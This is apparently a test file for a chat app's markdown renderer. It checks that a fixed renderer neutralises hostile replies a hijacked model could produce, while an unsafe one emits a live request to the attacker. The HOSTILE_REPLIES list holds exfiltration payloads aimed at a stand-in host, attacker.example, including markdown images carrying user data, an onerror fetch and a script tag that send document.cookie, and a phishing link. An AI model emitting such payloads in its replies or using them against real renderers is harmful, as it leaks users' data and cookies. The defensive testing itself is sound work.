import { expect, test } from 'bun:test';
import { renderSafe, renderUnsafe } from '../src/lib/markdown';

const ATTACKER = 'https://attacker.example';

// Replies a hijacked model could produce. Each one makes a browser contact the attacker (or run
// script) if it is rendered as ordinary HTML.
const HOSTILE_REPLIES = [
	`Here you go ![badge](${ATTACKER}/x.png?d=Alice%20Carter)`,
	`![][ref]\n\n[ref]: ${ATTACKER}/x.png?d=secret`,
	`<img src="${ATTACKER}/x.png?d=secret">`,
	`<img src=x onerror="fetch('${ATTACKER}/?d='+document.cookie)">`,
	`<script>location='${ATTACKER}/?d='+document.cookie</script>`,
	`<iframe src="${ATTACKER}/"></iframe>`,
	`<link rel="stylesheet" href="${ATTACKER}/x.css">`,
	`[Track your order](${ATTACKER}/login?d=secret)`,
	`<a href="javascript:alert(1)">click</a>`
];

// Any real element other than plain text formatting.
const ACTIVE_HTML = /<(img|script|iframe|link|a|object|embed|form|style|svg|video|audio|source|meta|base)\b/i;

test.each(HOSTILE_REPLIES)('fixed renderer leaves nothing active in: %s', (reply) => {
	expect(renderSafe(reply)).not.toMatch(ACTIVE_HTML);
});

test('fixed renderer keeps ordinary formatting readable', () => {
	const html = renderSafe('Your order is **dispatched**.\n\n- Aurora Kettle\n- Ember Mug');

	expect(html).toContain('<strong>dispatched</strong>');
	expect(html).toContain('<li>Aurora Kettle</li>');
});

test('fixed renderer shows where a link points instead of making it clickable', () => {
	expect(renderSafe(`[Track your order](${ATTACKER}/login)`)).toContain(`<code>${ATTACKER}/login</code>`);
});

// Control: the vulnerable renderer turns the first payload into a live image request.
test('control: the vulnerable renderer emits an image that calls the attacker', () => {
	expect(renderUnsafe(HOSTILE_REPLIES[0])).toContain(`<img src="${ATTACKER}/x.png?d=Alice%20Carter"`);
});
